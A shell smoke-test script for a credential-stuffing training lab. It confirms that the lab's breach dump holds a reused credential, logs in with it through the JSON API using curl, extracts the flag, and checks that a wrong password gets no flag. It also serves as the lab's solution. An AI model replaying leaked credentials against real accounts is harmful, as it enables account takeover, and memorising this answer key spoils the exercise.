# Smoke test for lab 01 (credential stuffing). Sourced by labs/smoke-test.sh.
# low/medium/high all serve the flag to a valid login — the defenses (rate limit,
# CAPTCHA) slow automation, they don't block a legitimate session. `impossible`
# adds MFA, so even the correct leaked password can't reach the account → no flag.
# We also assert the breach dump ships the reused credential (the lab's premise).
#
# The app is now a React SPA on a Fastify JSON API: log in at POST /api/login
# (JSON body) and read the flag from GET /api/me — the same requests any HTTP
# tool (Burp, curl, hydra with a JSON payload) would send.
SMOKE_CASES="low:flag medium:flag high:flag impossible:noflag"

smoke_solve() { # base_url level
  local B="$1"
  # premise check: the leaked combo list must contain the one reused credential
  curl -s "$B/dump.txt" | grep -q 'j.reyes@corp.local:sunshine' || { echo ""; return; }
  # exploit payoff: a valid login yields an authenticated session; /api/me reveals the flag
  curl -s -o /dev/null -c "$TMP/l1jar" \
    -H 'Content-Type: application/json' \
    --data '{"email":"j.reyes@corp.local","password":"sunshine"}' "$B/api/login"
  curl -s -b "$TMP/l1jar" "$B/api/me" | grep -oE 'FLAG\{[^}]+\}'
}

# Negative: a WRONG credential must never yield a flag (proves auth actually validates,
# not that the app hands out the flag to anyone who posts to /login).
SMOKE_NEG="low"
smoke_block() { # base_url level
  local B="$1"
  curl -s -o /dev/null -c "$TMP/l1neg" -H 'Content-Type: application/json' \
    --data '{"email":"a.chen@corp.local","password":"letmein"}' "$B/api/login"
  curl -s -b "$TMP/l1neg" "$B/api/me" | grep -oE 'FLAG\{[^}]+\}'
}
